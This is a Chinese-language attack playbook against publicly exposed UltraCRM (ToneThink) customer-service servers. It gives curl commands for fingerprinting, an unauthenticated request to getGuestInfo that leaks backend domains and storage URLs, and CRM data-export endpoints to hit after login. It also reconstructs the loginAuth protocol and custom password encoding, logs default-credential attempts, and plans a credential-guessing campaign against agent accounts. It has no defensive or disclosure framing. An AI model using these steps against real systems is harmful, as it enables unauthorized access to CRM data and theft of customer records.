# UltraCRM (ToneThink) 公网暴露：getGuestInfo 配置泄露 + loginAuth base65 登录协议还原

## 前置条件
- 目标公网可达，无鉴权前置（登录页/agent 工作台均直接访问）。
- 滑块验证为纯前端实现，可脚本模拟。

## 1. 指纹与入口
```
curl -i http://<TARGET>:28080/
# 200, title "UltraCRM by ToneThink.Soft", Set-Cookie: UltraCRMSID_28080
```
入口面：
- 登录页：/login/index.html（"欢迎您使用 UltraCRM 客户服务中心"）
- 座席工作台：/web_desk/index.html
- 验证码：/login/validateCode?ValidType=math

## 2. 未授权配置泄露（核心）
```
curl -X POST http://<TARGET>:28080/webcall/chat/guest/getGuestInfo \
  -H 'Content-Type: application/json' -d '{}'
```
判据（成立）：返回 `{"msg":"OK","code":200,"data":"{\"mci_ip\":\"<真实后端域名>\",\"dfs_url\":\"https://<真实后端域名>:19000\"...}"}`。
- 泄露 DFS 存储地址与真实服务域名，可用于测绘同栈资产 / 顺藤摸后端。

## 3. 数据接口（需登录，是拿座席账号后的数据出口）
```
curl -X POST http://<TARGET>:28080/common/fun_form/getGrid -d '{}'
curl -X POST http://<TARGET>:28080/common/fun_form/getField -d '{}'
curl -X POST http://<TARGET>:28080/common/fun_form/get_desc_data -d '{}'
```
判据：未登录返回 `{"msg":"非预期用户请求登录","code":400,"errorCode":401}` —— 接口存在、受登录保护。拿到座席会话后这些是 CRM 表格/表单数据出口。

## 4. 登录协议（已还原，参数组装待对齐）
```
POST http://<TARGET>:28080/bryc/api/login/loginAuth
Content-Type: application/x-www-form-urlencoded

login_uid=<base64(用户名)>&login_pwd=<base65(密码)>&login_ext=<分机>&login_yzm=<验证码>&login_type=<类型>
```
- login_uid：标准 base64。
- login_pwd：base65 = 自定义 base64 + 字母表镜像变换 + 校验位，已用 Python 完整复现（脚本另存 b65.py）。
- 实测 admin/admin、admin/123456、test/123456 均返回：
  `{"ret":"FAIL","data":"用户名或密码不能为空！","cmd":"login"}`
  → 说明编码算法对了但**参数组装未对齐前端**（疑似还缺 login_ext / 会话 cookie / 字段名大小写）。

## 失败常见原因 / 下一步
- 返回"用户名或密码不能为空"：不是密码错，是请求参数没对齐。用浏览器真机跑一次真实登录页，抓 loginAuth 的原始请求（含全部表单字段、cookie、验证码会话），逐字段对齐。
- 401"非预期用户请求登录"：接口存在但无会话，需先完成 loginAuth 拿 UltraCRMSID cookie。
- 对齐后即可对座席账号（admin / 8001-8099 / 座席工号）做低速率凭据强度验证。